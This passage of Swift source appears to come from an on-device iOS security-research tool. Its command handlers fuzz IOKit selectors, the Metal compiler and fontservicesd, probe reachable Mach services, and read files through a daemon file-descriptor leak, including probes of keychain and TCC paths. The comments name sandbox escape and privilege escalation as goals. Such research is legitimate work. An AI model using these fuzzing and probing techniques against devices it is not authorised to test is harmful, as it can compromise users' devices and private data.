        let fname = base.split(separator: "-").dropLast(2).joined(separator: "-")
        let dump = CMFdLeak.readDump(path: path, limit: 400_000).joined(separator: "\n")
        func rex(_ pattern: String) -> String? {
            guard let re = try? NSRegularExpression(pattern: pattern) else { return nil }
            let ns = dump as NSString
            guard let m = re.firstMatch(in: dump, range: NSRange(location: 0, length: ns.length)),
                  m.numberOfRanges > 1 else { return nil }
            let r = m.range(at: 1)
            guard r.location != NSNotFound else { return nil }
            return ns.substring(with: r)
        }
        let uid = rex(#""userID"\s*:\s*(\d+)"#) ?? rex(#""userID"\s*:\s*"(\d+)"#) ?? "?"
        let proc = rex(#""procName"\s*:\s*"([^"]+)"#)
            ?? rex(#""name"\s*:\s*"([^"]+)"#) ?? String(fname)
        return "\(proc)(uid=\(uid))"
    }

    private func cmdQLTest(args: [String]) -> String {
        let files = args.isEmpty ? ["crash_shading_type5.pdf"] : args
        let hold = 4.0
        let crashDir = "/private/var/mobile/Library/Logs/CrashReporter"
        // Count EVERY new crash report, not just QuickLookUIExtension: an image
        // preview may die in a thumbnail or decode service instead, and counting
        // one process name would be blind to exactly the hits worth finding.
        func crashSet() -> Set<String> {
            Set(CMFdLeak.enumerateNames(path: crashDir, limit: 400)
                .filter { $0.hasSuffix(".ips") })
        }
        var out: [String] = ["qltest: \(files.count) file(s), hold \(Int(hold))s"]
        for name in files {
            let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
            guard FileManager.default.fileExists(atPath: path) else {
                out.append("  \(name): MISSING")
                continue
            }
            let before = crashSet()
            let ok = presentPreview(path: path, hold: hold)
            let after = crashSet()
            let new = after.subtracting(before)
            // Collapse the -N.0001/-N.0002 suffix noise: one crash produces several.
            let procs = Set(new.map { n -> String in
                let base = n.replacingOccurrences(of: ".ips", with: "")
                return base.split(separator: "-").dropLast(2).joined(separator: "-")
            })
            var detail = procs.isEmpty ? "" : "  crashed: " + procs.sorted().joined(separator: ", ")
            // Read each new report's own userID/procName: this is what turns a
            // crash into an ESCALATION signal (uid 0) or rules it out (uid 501).
            if !new.isEmpty {
                let idents = new.sorted().map { ipsIdentity($0) }
                detail += "\n      " + idents.joined(separator: "\n      ")
            }
            out.append("  \(String(format: "%-28@", name as NSString))"
                       + " new-crashes \(new.count)\(detail)"
                       + (ok ? "" : "  [present failed]"))
        }
        return out.joined(separator: "\n") + "\n"
    }

    // MARK: - cmkey (fuzz one opcode's message body)
    private func cmdCMKey(args: [String]) -> String {
        guard let first = args.first else { return "usage: cmkey <OPCODE>\n" }
        let path = "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb"
        var v: UInt32 = 0
        for u in Array(first.utf8).prefix(4) { v = (v << 8) | UInt32(u) }
        return CMFdLeak.keyMatrix(opcodeName: first, cc: v, path: path)
            .joined(separator: "\n") + "\n"
    }

    /// cmraw [CCCC ...] — probe the daemon WITHOUT the memory-origin handshake.
    private func cmdCMRaw(args: [String]) -> String {
        let path = "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb"
        func cc(_ s: String) -> UInt32 {
            var v: UInt32 = 0
            for u in Array(s.utf8).prefix(4) { v = (v << 8) | UInt32(u) }
            return v
        }
        let list = args.isEmpty ? ["Curl", "Cobj", "zzzz"] : args
        return CMFdLeak.rawProbe(opcodes: list.map { ($0, cc($0)) }, path: path)
            .joined(separator: "\n") + "\n"
    }

    private func cmdCMOp(args: [String]) -> String {
        let path = "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb"
        func cc(_ s: String) -> UInt32 {
            var v: UInt32 = 0
            for u in Array(s.utf8).prefix(4) { v = (v << 8) | UInt32(u) }
            return v
        }
        let list: [String] = args.isEmpty
            ? ["Curl", "zzzz", "aaaa", "Read", "Writ", "Clos", "Stal", "Fdsc", "GetL",
               "Info", "Size", "Seek", "Stat", "Open", "Dele", "List", "Sync", "Flus",
               "Copy", "MapF", "Lock", "Touc", "Updt", "Purg"]
            : args
        let named = list.map { ($0, cc($0)) }
        return CMFdLeak.probeLoop(opcodes: named, path: path, timeout: 2)
            .joined(separator: "\n") + "\n"
    }

    private func cmdFdLeak(args: [String]) -> String {
        // `fdleak -w [DIR]` runs the write arm (create/write attempt against a
        // non-existent path in DIR). Everything else is the read/enumerate arm.
        if args.first == "-read" {
            guard args.count > 1 else { return "usage: fdleak -read <path> [maxBytes]\n" }
            let lim = args.count > 2 ? (Int(args[2]) ?? 4000) : 4000
            return CMFdLeak.readDump(path: args[1], limit: lim).joined(separator: "\n") + "\n"
        }
        if args.first == "-w" {
            let dir = args.count > 1
                ? args[1]
                : "/private/var/mobile/Media/iTunes_Control/iTunes"
            return CMFdLeak.writeArm(dir: dir).joined(separator: "\n") + "\n"
        }
        let target = args.first
            ?? "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb"
        // Boundary probes: paths that must NOT be reachable. Two distinct server
        // codes disclose existence without granting access, so the negative
        // result is recorded rather than assumed.
        let boundary = [
            "/private/var/mobile/Library/TCC/TCC.db",
            "/private/var/Keychains/keychain-2.db",
            "/private/var/mobile/Library/Safari",
            "/private/var/mobile/Media/DCIM",
            "/private/var/mobile/Media/iTunes_Control/iTunes",
            "/nonexistent/cinder27-control",
        ]
        let probes = args.count > 1 ? Array(args.dropFirst()) : boundary
        return CMFdLeak.run(path: target, probes: probes).joined(separator: "\n") + "\n"
    }

    // MARK: - xpcsend (deliver a message to an arbitrary mach service)
    //
    // `svclookup` shows which root MachServices resolve in our namespace; that
    // is only *visibility*. This sends an actual dictionary and classifies the
    // reply, which is the half that decides whether the name is a real input
    // surface. Control = the bytestream service (known reachable). Usage:
    //   xpcsend <mach-service-name> [key=value ...]
    // Values parse as decimal/0x hex → uint64, otherwise a string.
    private func cmdXPCSend(args: [String]) -> String {
        guard let svc = args.first else {
            return "usage: xpcsend <mach-service> [key=value ...]\n"
        }
        var pairs: [(String, String)] = []
        for a in args.dropFirst() {
            if let eq = a.firstIndex(of: "=") {
                pairs.append((String(a[a.startIndex..<eq]),
                              String(a[a.index(after: eq)...])))
            } else {
                pairs.append((a, ""))
            }
        }
        return CMFdLeak.rawSend(service: svc, pairs: pairs).joined(separator: "\n") + "\n"
    }

    // MARK: - dyld (loaded image inventory)
    //
    // Decides whether Metal shader compilation happens in THIS process. If a
    // compiler library is mapped here, then a compiler bug crashes us — which is
    // worthless for privilege escalation, and would invalidate the "daemon-side
    // parser" premise of the Metal foothold. `ps` cannot answer it: process
    // enumeration is denied in this container (5 lines visible).
    private func cmdDyld(args: [String]) -> String {
        let filters = args.isEmpty ? ["metal", "compil", "gpu", "agx", "llvm"]
                                   : args.map { $0.lowercased() }
        // Not exposed to Swift; reach them through the default handle.
        let rtld = UnsafeMutableRawPointer(bitPattern: -2)
        guard let fCount = dlsym(rtld, "_dyld_image_count"),
              let fName = dlsym(rtld, "_dyld_get_image_name") else {
            return "dyld: dlsym failed\n"
        }
        typealias CountFn = @convention(c) () -> UInt32
        typealias NameFn = @convention(c) (UInt32) -> UnsafePointer<CChar>?
        let imageCount = unsafeBitCast(fCount, to: CountFn.self)
        let imageName = unsafeBitCast(fName, to: NameFn.self)

        let total = imageCount()
        var lines = ["dyld: \(total) image(s) loaded"]
        var hits: [String] = []
        for i in 0..<total {
            guard let cname = imageName(i) else { continue }
            let path = String(cString: cname)
            let low = path.lowercased()
            if filters.contains(where: { low.contains($0) }) {
                hits.append("  " + (path as NSString).lastPathComponent + "   <- " + path)
            }
        }
        lines.append("  matching \(filters.joined(separator: "/")): \(hits.count)")
        lines.append(contentsOf: hits.prefix(24))
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - mtfuzz (fuzz the Metal compiler path)
    private func cmdMTFuzz(args: [String]) -> String {
        let secs = Double(args.first ?? "30") ?? 30
        // Seed is a parameter: a fixed seed replays the identical input sequence
        // every run, so repeated runs would add no coverage at all.
        let seed: UInt64 = args.count > 1 ? (UInt64(args[1], radix: 16) ?? 0x51ADE) : 0x51ADE
        return MetalFuzz.fuzz(seconds: secs, seed: seed).joined(separator: "\n") + "\n"
    }

    // MARK: - mtshader (probe the Metal compiler path)
    private func cmdMTShader(args: [String]) -> String {
        let mode = args.first ?? "valid"
        let text: String
        switch mode {
        case "garbage":
            text = String(repeating: "@#$%^&*()\n", count: 200)
        case "deep":
            // Deeply nested expression: the classic parser/compiler stressor.
            text = "#include <metal_stdlib>\nusing namespace metal;\n"
                 + "kernel void k(device float *o [[buffer(0)]]) {\n"
                 + "  o[0] = " + String(repeating: "(", count: 400) + "1.0"
                 + String(repeating: ")", count: 400) + ";\n}\n"
        case "tmpl":
            // Template recursion. The bracket-nesting path is explicitly capped
            // at 256, but template instantiation is a different recursion in the
            // frontend and historically the one that exhausts the stack.
            text = """
            #include <metal_stdlib>
            using namespace metal;
            template<int N> struct R { static constant int v = R<N-1>::v + 1; };
            template<> struct R<0> { static constant int v = 0; };
            kernel void k(device int *o [[buffer(0)]]) { o[0] = R<20000>::v; }
            """
        case "macro":
            // Recursive macro expansion depth.
            text = (0..<2000).map { "#define M\($0) M\($0 + 1)" }.joined(separator: "\n")
                 + "\nkernel void k(device int *o [[buffer(0)]]) { o[0] = M0; }\n"
        default:
            text = """
            #include <metal_stdlib>
            using namespace metal;
            kernel void add(device float *a [[buffer(0)]],
                            device float *b [[buffer(1)]],
                            uint i [[thread_position_in_grid]]) {
                a[i] = a[i] + b[i];
            }
            """
        }
        return MetalFuzz.shader(text, label: mode).joined(separator: "\n") + "\n"
    }

    // MARK: - fontprobe (in-process oracle against com.apple.fontservicesd)
    //
    // The userspace entry point. Font parsing happens INSIDE fontservicesd, not
    // in this process, so a memory bug there is code execution in a daemon that
    // our sandbox could not otherwise reach — unlike feeding a malformed image
    // to ImageIO, which only kills us.
    //
    // Crash oracle: Mach port names are TASK-LOCAL, so comparing the port across
    // app launches is meaningless (measured: the same service gave 0x5c1b and
    // 0x611b with the daemon untouched). Inside ONE process it is valid: look up
    // fontservicesd, hand it a font, look it up again. If the daemon died its
    // held send right becomes a dead name and the second lookup differs.
    //
    // Control first: register a VALID font and require that the port does not
    // move and the call succeeds. Only then is a mutation result meaningful.
    private func cmdFontProbe(args: [String]) -> String {
        guard let lib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else {
            return "fontprobe: dlopen failed\n"
        }
        defer { dlclose(lib) }
        typealias GetPort = @convention(c) (UInt32, Int32, UnsafeMutablePointer<UInt32>?) -> Int32
        typealias Lookup = @convention(c) (UInt32, UnsafePointer<CChar>,
                                           UnsafeMutablePointer<UInt32>?, Int32, UInt64) -> Int32
        typealias Dealloc = @convention(c) (UInt32, UInt32) -> Int32
        guard let fTask = dlsym(lib, "mach_task_self_"),
              let fGet = dlsym(lib, "task_get_special_port"),
              let fLook = dlsym(lib, "bootstrap_look_up2"),
              let fDealloc = dlsym(lib, "mach_port_deallocate") else {
            return "fontprobe: dlsym failed\n"
        }
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        let getPort = unsafeBitCast(fGet, to: GetPort.self)
        let look = unsafeBitCast(fLook, to: Lookup.self)
        let dealloc = unsafeBitCast(fDealloc, to: Dealloc.self)

        var bp: UInt32 = 0
        _ = getPort(task, 4, &bp)
        let svc = "com.apple.fontservicesd"
        func fontPort() -> UInt32 {
            var p: UInt32 = 0
            _ = svc.withCString { look(bp, $0, &p, 0, 0) }
            return p
        }

        let before = fontPort()
        var lines = ["fontprobe: fontservicesd port before = 0x\(String(before, radix: 16))"]

        // Source font. Default is a real system font so the control is genuine.
        let src = args.first ?? "/System/Library/Fonts/Core/TimesNewRoman.ttf"
        guard let data = try? Data(contentsOf: URL(fileURLWithPath: src)), !data.isEmpty else {
            lines.append("  cannot read \(src) — no control possible")
            if before != 0 { _ = dealloc(task, before) }
            return lines.joined(separator: "\n") + "\n"
        }
        let dst = NSTemporaryDirectory() + "probe_\(data.count).ttf"
        try? data.write(to: URL(fileURLWithPath: dst))
        lines.append("  source: \(src) (\(data.count) bytes, "
                     + "sha \(Core.contentClass(data)))")

        var err: Unmanaged<CFError>?
        // Scope matters: .user was measured to fail with 307 (NotAuthorized),
        // so try each and report which is even permitted before drawing any
        // conclusion about the daemon.
        let scopeName = args.count > 1 ? args[1] : "process"
        let scope: CTFontManagerScope = scopeName == "user" ? .user
            : scopeName == "persistent" ? .persistent : .process
        let ok = CTFontManagerRegisterFontsForURL(URL(fileURLWithPath: dst) as CFURL,
                                                  scope, &err)
        lines.append("  register(.\(scopeName)) -> \(ok ? "true" : "false")")
        if let e = err?.takeRetainedValue() {
            lines.append("  error: \(e)")
        }

        let after = fontPort()
        lines.append("  fontservicesd port after  = 0x\(String(after, radix: 16))")
        if before != 0 && after != 0 && before == after {
            lines.append("  ORACLE: port unchanged — daemon alive after parsing")
        } else if before != 0 && after != before {
            lines.append("  ORACLE: **PORT CHANGED** — daemon restarted (it died)")
        } else {
            lines.append("  ORACLE: inconclusive (port unavailable before or after)")
        }
        if before != 0 { _ = dealloc(task, before) }
        if after != 0 && after != before { _ = dealloc(task, after) }
        try? FileManager.default.removeItem(atPath: dst)
        return lines.joined(separator: "\n") + "\n"
    }


    //
    // The IOKit map answered "which kernel user clients can I open". This answers
    // the userspace equivalent: "which Mach services can I send a message to".
    // That is where a sandbox escape starts — a daemon that trusts app-supplied
    // data. `bootstrap_look_up2` returning KERN_SUCCESS means the service is
    // reachable and worth feeding malformed input.
    //
    // Names are looked up one at a time; a failure is BOOTSTRAP_UNKNOWN_SERVICE
    // (3, not present / not in this sandbox's allow-list) or a sandbox denial
    // (1102/other). Only success matters here.
    private func cmdSvcLookup(args: [String]) -> String {
        var names = args
        if names.isEmpty {
            names = ["com.apple.mediaserverd", "com.apple.audio.coreaudiod",
                     "com.apple.audio.audiohald", "com.apple.backboardd",
                     "com.apple.SpringBoard", "com.apple.frontboard.systemappservices",
                     "com.apple.runningboardd", "com.apple.windowserver",
                     "com.apple.system.logger", "com.apple.system.notification_center",
                     "com.apple.distributed_notifications", "com.apple.cfprefsd",
                     "com.apple.securityd", "com.apple.powerd",
                     "com.apple.iohideventsystem", "com.apple.IOAccelerator",
                     "com.apple.networkd", "com.apple.mDNSResponder",
                     "com.apple.NSURLSession-work", "com.apple.WebKit.Networking",
                     "com.apple.corereportd", "com.apple.diagnosticd",
                     "com.apple.locationd", "com.apple.contactsd",
                     "com.apple.imagent", "com.apple.identityservicesd",
                     "com.apple.telephonyutilities.callservicesd",
                     "com.apple.accessibility.axAuditDaemon",
                     "com.apple.fontservicesd", "com.apple.TextInput.kbd",
                     "com.apple.SystemConfiguration", "com.apple.airplay",
                     "com.apple.symptom_diagnostics", "com.apple.analyticsd",
                     "com.apple.PerfPowerServices", "com.apple.MobileGestalt"]
        }
        guard let lib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else {
            return "svclookup: dlopen libSystem failed\n"
        }
        defer { dlclose(lib) }
        typealias GetPort = @convention(c) (UInt32, Int32,
                                            UnsafeMutablePointer<UInt32>?) -> Int32
        typealias Lookup = @convention(c) (UInt32, UnsafePointer<CChar>,
                                           UnsafeMutablePointer<UInt32>?,
                                           Int32, UInt64) -> Int32
        guard let fTask = dlsym(lib, "mach_task_self_"),
              let fGet = dlsym(lib, "task_get_special_port"),
              let fLook = dlsym(lib, "bootstrap_look_up2"),
              let fDealloc = dlsym(lib, "mach_port_deallocate") else {
            return "svclookup: dlsym failed (bootstrap_look_up2 missing)\n"
        }
        typealias Dealloc = @convention(c) (UInt32, UInt32) -> Int32
        let dealloc = unsafeBitCast(fDealloc, to: Dealloc.self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        let getPort = unsafeBitCast(fGet, to: GetPort.self)
        let look = unsafeBitCast(fLook, to: Lookup.self)
        let TASK_BOOTSTRAP_PORT: Int32 = 4
        var bp: UInt32 = 0
        let gp = getPort(task, TASK_BOOTSTRAP_PORT, &bp)
        var lines = ["svclookup: bootstrap port 0x\(String(bp, radix: 16)) "
                     + "(task_get_special_port=0x\(String(UInt32(bitPattern: gp), radix: 16)))",
                     "  \(names.count) name(s) tried"]
        var reachable: [String] = []
        for n in names {
            var port: UInt32 = 0
            let kr = n.withCString { look(bp, $0, &port, 0, 0) }
            if kr == 0 && port != 0 {
                reachable.append(n)
                lines.append("  REACHABLE  \(n)  port 0x\(String(port, radix: 16))")
                // Release the send right: leaking one per name per call adds up
                // over a campaign and was pointless resource churn.
                _ = dealloc(task, port)
            }
        }
        lines.append("  reachable: \(reachable.count)/\(names.count)")
        return lines.joined(separator: "\n") + "\n"
    }


    private func cmdAGXFuzz(args: [String]) -> String {
        let secs = Double(args.first ?? "30") ?? 30
        let seed: UInt64 = args.count > 1 ? (UInt64(args[1], radix: 16) ?? 0xA6F0) : 0xA6F0
        return MetalFuzz.AGXFuzz.run(seconds: secs, seed: seed).joined(separator: "\n") + "\n"
    }

    // MARK: - metalblit (time ONE blit at chosen offsets)
    private func cmdMetalBlit(args: [String]) -> String {
        func num(_ i: Int, _ d: Int) -> Int {
            guard args.count > i, let v = Int(args[i]) else { return d }
            return v
        }
        return MetalFuzz.blit(off: num(0, 0), doff: num(1, 0), len: num(2, 1))
            .joined(separator: "\n") + "\n"
    }

    // MARK: - fuzzsvc (in-app selector fuzzer — removes the host round-trip)
    //
    // Why in-app. Driving fuzzing from the host means one SSH command per call,
    // and a piped session of ~48 commands hangs the shell thread (measured twice
    // here), so every sweep had to be chunked and restarted. Running the loop
    // inside a single command removes both limits: thousands of calls per
    // invocation, no long-lived session to hang, and one compact digest that
    // always fits a single read.
    //
    // It opens each service ONCE and sweeps selector × shape in-process. Results
    // are filtered to "anything that is not kIOReturnBadArgument", because
    // BadArgument is the dispatcher rejecting our declared shape — everything
    // else means execution got further.
    private func cmdFuzzSvc(args: [String]) -> String {
        // optional "max=<n>" selects the selector ceiling (default 48)
        var rest = args
        var maxSel = 48
        var minSel = 0
        if let i = rest.firstIndex(where: { $0.hasPrefix("max=") }) {
            maxSel = Int(rest[i].dropFirst(4)) ?? 48
            rest.remove(at: i)
        }
        if let i = rest.firstIndex(where: { $0.hasPrefix("min=") }) {
            minSel = Int(rest[i].dropFirst(4)) ?? 0
            rest.remove(at: i)
        }
        let seconds = Double(rest.first ?? "5") ?? 5
        let services = rest.count > 1 ? Array(rest.dropFirst())
                                      : ["IOSurfaceRoot", "IOMobileFramebuffer",
                                         "AppleJPEGDriver", "AGXAccelerator"]
        // (scalarIn, structIn, scalarOut, structOut) shapes; scalarOutputCount and
        // structureOutputSize matter too: a method declaring scalarOut=1 rejects an
        // app that passes scalarOutputCount=0 with kIOReturnBadArgument, which is
        // otherwise indistinguishable from "wrong scalarInputCount".
        let shapes: [(Int, Int, Int, Int)] = [
            (0, 0, 0, 0), (1, 0, 0, 0), (2, 0, 0, 0), (3, 0, 0, 0), (4, 0, 0, 0),
            (5, 0, 0, 0), (6, 0, 0, 0), (8, 0, 0, 0), (12, 0, 0, 0), (16, 0, 0, 0),
            (0, 0, 1, 0), (1, 0, 1, 0), (2, 0, 1, 0), (1, 0, 2, 0),
            (0, 4, 0, 0), (0, 8, 0, 0), (0, 12, 0, 0), (0, 16, 0, 0), (0, 24, 0, 0),
            (0, 32, 0, 0), (0, 48, 0, 0), (0, 64, 0, 0), (0, 128, 0, 0),
            (0, 8, 0, 8), (1, 8, 1, 8), (2, 16, 1, 16),
            // Large-structure shapes: a method declaring structureInputSize=0x58,
            // 0x100, 0x408 or 0x1000 rejects everything smaller with BadArgument,
            // so without these the selector is invisible (proven on IOGPU sel2).
            (0, 0x58, 0, 0), (1, 0x58, 0, 0), (0, 0x100, 0, 0), (0, 0x408, 0, 0),
            (0, 0x1000, 0, 0), (0, 0, 0, 0x58), (0, 0, 0, 0x100), (0, 0, 0, 0x408),
            (1, 0x58, 1, 0x58), (0, 0x100, 0, 0x100), (0, 0x58, 0, 0x58),
            (2, 0x58, 1, 0x58), (0, 0x400, 0, 0x400), (0, 0x1000, 0, 0x1000),
        ]

        var lines = ["fuzzsvc: \(services.count) service(s), \(seconds)s budget, "
                     + "selectors 0..<\(maxSel), \(shapes.count) shapes"]
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                               RTLD_LAZY) else {
            return "fuzzsvc: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fGetClass = dlsym(kit, "IOObjectGetClass"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "fuzzsvc: dlsym missing\n"
        }
        let ioGetClass = unsafeBitCast(fGetClass, to:
            (@convention(c) (UInt32, UnsafeMutablePointer<CChar>?) -> Int32).self)
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        let deadline = Date().addingTimeInterval(seconds)
        var totalCalls = 0

        for name in services {
            guard let dict = ioMatch(name) else { continue }
            let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
            if svc == 0 { lines.append("  \(name): not present"); continue }
            // try a few open types; keep the first that succeeds
            var conn: UInt32 = 0
            var usedType: UInt32 = 0
            var opened = false
            for t: UInt32 in 0...3 {
                conn = 0
                if ioOpen(svc, task, t, &conn) == 0 && conn != 0 {
                    usedType = t; opened = true; break
                }
            }
            if !opened { lines.append("  \(name): cannot open (t0..t3)"); continue }

            // The class of the IOUserClient the service actually instantiated.
            // IOServiceOpen hands back a Mach port whose object is the user
            // client, so IOObjectGetClass on the connect handle names the class
            // that will receive every IOConnectCallMethod below — ground truth
            // the static vtable/symbol map kept getting wrong.
            var cname = [CChar](repeating: 0, count: 128)
            let ckr = cname.withUnsafeMutableBufferPointer { bp -> Int32 in
                ioGetClass(conn, bp.baseAddress)
            }
            let connClass = ckr == 0 ? String(cString: cname) : "?\((ckr))"

            var hits: [(Int, Int, Int, Int, Int, UInt32)] = []
            outer: for sel in minSel..<maxSel {
                for (si, st, soc, sos) in shapes {
                    if Date() > deadline { break outer }
                    var input = [UInt64](repeating: 0, count: max(si, 1))
                    var sIn = [UInt8](repeating: 0, count: max(st, 1))
                    var sOut = [UInt8](repeating: 0, count: max(sos, 1))
                    var out = [UInt64](repeating: 0, count: max(soc, 1))
                    var soCnt: UInt32 = UInt32(soc)
                    var stoCnt = sos
                    let kr = sIn.withUnsafeBytes { src -> Int32 in
                        sOut.withUnsafeMutableBytes { dst -> Int32 in
                            call(conn, UInt32(sel), input, UInt32(si),
                                 src.baseAddress!, st, &out, &soCnt,
                                 dst.baseAddress!, &stoCnt)
                        }
                    }
                    totalCalls += 1
                    let code = UInt32(bitPattern: kr)
                    if code != 0xe00002c2 {
                        hits.append((sel, si, st, soc, sos, code))
                    }
                }
            }
            _ = ioClose(conn)
            lines.append("  \(name): type \(usedType) client=\(connClass), \(hits.count) non-BadArgument")
            // compact, complete per-selector summary: no truncation
            var bySel: [Int: [(Int, Int, Int, Int, UInt32)]] = [:]
            for (sel, si, st, soc, sos, code) in hits {
                bySel[sel, default: []].append((si, st, soc, sos, code))
            }
            for sel in bySel.keys.sorted() {
                let hs = bySel[sel]!
                var counts: [UInt32: Int] = [:]
                for (_, _, _, _, c) in hs { counts[c, default: 0] += 1 }
                let desc = counts.sorted { $0.key < $1.key }
                    .map { String(format: "0x%08x x%d", $0.key, $0.value) }
                    .joined(separator: " ")
                lines.append(String(format: "     sel %-3d [%d] %@", sel, hs.count, desc))
                for (si, st, soc, sos, c) in hs where c != 0xe00002c7 {
                    lines.append(String(format: "         si=%-2d st=%-3d so=%-2d stosz=%-3d -> 0x%08x",
                                        si, st, soc, sos, c))
                }
            }
        }
        lines.append("  total calls: \(totalCalls)")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - selsweep (exact-declared-shape IOKit selector sweep)
    //
    // fuzzsvc above only reaches a selector when its declared
    // (scalarIn, structIn, scalarOut, structOut) tuple happens to be one of 36
    // hard-coded shapes, and it always passes zeroed input. The IOExternalMethod
    // dispatcher rejects any other declared shape with kIOReturnBadArgument
    // *before* the handler runs, so most of the selector space was never
    // entered. This command drives the exact tuple published by every backing
    // kext (SvcSweepTable.swift, generated by lab/kc/gen_svc_sweep.py from the
    // kctriage IOExternalMethodDispatch inventory), across four input patterns,
    // and expands kIOUCVariableStructureSize (st/sos == -1) into a size ladder
    // because the dispatcher forwards those sizes to a handler that must bound
    // itself.
    //
    // Oracle ladder (same limit as §157: the app cannot see kernel-internal
    // writes):
    //   * a non-BadArgument return means the handler was entered (coverage)
    //   * a return that varies with the input pattern for a fixed shape means
    //     the handler's path reads attacker input (marked '*')
    //   * changed guard bytes past the declared output size
    //   * a panic/reboot: selsweep_journal.log's last "PRE svc= sel=" names the
    //     service+selector in flight; re-run with svc=/sel= to bisect.
    // MARK: - cfuzz (randomized-content IOKit selector fuzz, one client)
    //
    // The pattern sweeps (selsweep/fuzzsvc) fire fixed, mostly-zero content,
    // and each SSH command leaks 2 pipe FDs (ShellProcess.spawn throws on the
    // sandbox EPERM posix_spawn after opening the pipes — STATUS §170), so a
    // host-driven per-call fuzzer wedges the listener after a few hundred
    // calls. cfuzz keeps each selector's declared shape but randomizes the
    // scalar and structure input across many iterations inside ONE on-device
    // call — a whole campaign costs one SSH connection — compares every return
    // code to the zeroed-content baseline for the same shape, journals each
    // iteration for crash bisection, and reports drift.
    //
    //   cfuzz svc=NAME [sel=N] [si=N] st=HEX [so=N] [sto=HEX] [type=T] [async]
    //         [iters=N] [seed=HEX] [set=off:val:width,..]
    private func cmdContentFuzz(args: [String]) -> String {
        var service = "AppleJPEGDriver"
        var sel: UInt32 = 1
        var sic = 0
        var st = 88
        var soc = 0
        var sos = 88
        var iters = 200
        var seed: UInt64 = 0x1234_5678_9abc_def0
        var useAsync = false
        var openType: UInt32 = 0
        var fixed: [(Int, UInt64, Int)] = []
        for a in args {
            if let r = a.range(of: "=") {
                let k = String(a[..<r.lowerBound]); let v = String(a[r.upperBound...])
                switch k {
                case "svc": service = v
                case "sel": sel = UInt32(v) ?? sel
                case "si": sic = Int(v) ?? sic
                case "st": st = Int(v, radix: 16) ?? (Int(v) ?? st)
                case "so": soc = Int(v) ?? soc
                case "sto": sos = Int(v, radix: 16) ?? (Int(v) ?? sos)
                case "type": openType = UInt32(v) ?? openType
                case "iters": iters = max(1, min(20000, Int(v) ?? iters))
                case "seed": seed = UInt64(v, radix: 16) ?? seed
                case "set":
                    for item in v.split(separator: ",") {
                        let p = item.split(separator: ":")
                        if p.count >= 2, let off = Int(p[0], radix: 16),
                           let val = UInt64(p[1], radix: 16) {
                            fixed.append((off, val, p.count >= 3 ? (Int(p[2]) ?? 4) : 4))
                        }
                    }
                default: break
                }
            } else if a == "async" { useAsync = true }
        }
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                               RTLD_LAZY) else { return "cfuzz: dlopen IOKit failed\n" }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "cfuzz: dlsym missing\n"
        }
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        typealias AMFn = @convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt64>?,
                                         UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let sync = unsafeBitCast(fCM, to: CMFn.self)
        var asyncCall: AMFn? = nil
        if useAsync, let f = dlsym(kit, "IOConnectCallAsyncMethod") {
            asyncCall = unsafeBitCast(f, to: AMFn.self)
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee

